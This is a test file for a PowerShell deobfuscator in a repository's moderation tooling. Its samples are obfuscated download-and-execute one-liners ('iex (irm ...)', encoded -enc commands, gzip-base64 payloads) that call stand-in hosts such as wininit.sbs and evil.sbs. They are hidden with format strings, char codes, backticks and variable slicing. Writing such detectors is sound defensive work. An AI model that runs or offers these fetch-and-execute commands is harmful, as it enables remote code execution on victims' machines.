import test from 'node:test';
import assert from 'node:assert/strict';
import zlib from 'node:zlib';
import { deobfuscatePowerShell } from '../../.github/moderation/deobfuscator.mjs';

test('evaluates PowerShell -f format operator from live screenshot sample', () => {
  const res = deobfuscatePowerShell('iex (irm ("win{0}it.s{1}s" -f "in","b"))', {
    inCodeBlock: true,
  });
  assert.match(res.text, /iex\s*\(irm\s+'wininit\.sbs'\)/i);
  assert.equal(res.stats.formatResolved.length, 1);
  assert.equal(res.stats.formatResolved[0].resolved, 'wininit.sbs');
});

test('evaluates nested and parenthesized -f format operator expressions', () => {
  const res = deobfuscatePowerShell(
    '& ("{1}{0}" -f ("ex","i")) (& ("{2}{0}{1}" -f @("r","m","i")) ("sy{0}g.{1}bs" -f "slo","s"))',
    { inCodeBlock: true },
  );
  assert.match(res.text, /& 'iex' \(& 'irm' 'syslog\.sbs'\)/);
  assert.equal(res.stats.formatResolved.length, 3);
});

test('folds string concatenation, char codes, arrays, and string reversals', () => {
  const concat = deobfuscatePowerShell("'ht' + 'tps://' + 'evil' + '.sbs'", { inCodeBlock: true });
  assert.equal(concat.text, "'https://evil.sbs'");

  const charArr = deobfuscatePowerShell(
    "[char[]](119,105,110,105,110,105,116,46,115,98,115) -join ''",
    { inCodeBlock: true },
  );
  assert.equal(charArr.text, "'wininit.sbs'");

  const charSingle = deobfuscatePowerShell('[char]105 + [char]101 + [char]120', {
    inCodeBlock: true,
  });
  assert.equal(charSingle.text, "'iex'");

  const reversed = deobfuscatePowerShell("'sbs.tininiw'[-1..-11] -join ''", {
    inCodeBlock: true,
  });
  assert.equal(reversed.text, "'wininit.sbs'");
});

test('strips backtick stuffing while preserving Markdown inline code outside fences', () => {
  const outsideAttack = deobfuscatePowerShell('i`e`x (I`nv`oke-R`est`Method win`init.sbs)', {
    inCodeBlock: false,
  });
  assert.equal(outsideAttack.text, 'iex (Invoke-RestMethod wininit.sbs)');
  assert.ok(outsideAttack.stats.backtickStuffingCount >= 5);

  const benignMd = deobfuscatePowerShell('Run `git status` and `npm test` please.', {
    inCodeBlock: false,
  });
  assert.equal(benignMd.stats.backtickStuffingCount, 0);
  assert.equal(benignMd.text, 'Run `git status` and `npm test` please.');
});

test('propagates simple variable constants and custom aliases', () => {
  const script = [
    '$a = "ht" + "tps://"',
    '$b = "win{0}it.s{1}s" -f "in","b"',
    'sal x Invoke-Expression',
    'sal r Invoke-RestMethod',
    'x (r "$a$b/fix")',
  ].join('\n');

  const res = deobfuscatePowerShell(script, { inCodeBlock: true });
  assert.match(res.text, /Invoke-Expression\s*\(Invoke-RestMethod\s+'https:\/\/wininit\.sbs\/fix'\)/);
});

test('evaluates Invoke-Obfuscation environment and built-in variable slicing', () => {
  const comspec = deobfuscatePowerShell(". ($env:ComSpec[4,15,25]-join'') (irm 'evil.sbs')", {
    inCodeBlock: true,
  });
  assert.match(comspec.text, /\.\s*'iex'\s*\(irm\s+'evil\.sbs'\)/i);
  assert.equal(comspec.stats.envVarSlicingCount, 1);

  const pshome = deobfuscatePowerShell("& ($PSHome[4]+$PSHome[30]+'x') (irm 'evil.sbs')", {
    inCodeBlock: true,
  });
  assert.match(pshome.text, /&\s*'iex'\s*\(irm\s+'evil\.sbs'\)/i);
});

test('recursively decodes UTF-16LE -EncodedCommand, GZip Base64, and inline FromBase64String', () => {
  const inner = 'iex (irm ("win{0}it.s{1}s" -f "in","b"))';
  const b64 = Buffer.from(inner, 'utf16le').toString('base64');
  const res = deobfuscatePowerShell(`powershell -nop -enc ${b64}`, { inCodeBlock: true });

  assert.equal(res.decodedPayloads.length, 1);
  assert.equal(res.decodedPayloads[0].source, 'encoded-command');
  assert.match(res.decodedPayloads[0].decoded[0].deobfuscatedText, /wininit\.sbs/);

  const gzB64 = zlib.gzipSync(Buffer.from('iex (irm "https://gz-evil.sbs/p")')).toString('base64');
  const gzRes = deobfuscatePowerShell(`[Convert]::FromBase64String('${gzB64}')`, {
    inCodeBlock: true,
  });
  assert.equal(gzRes.decodedPayloads[0].decoded[0].encoding, 'gzip-base64');
  assert.match(gzRes.decodedPayloads[0].decoded[0].deobfuscatedText, /gz-evil\.sbs/);
});
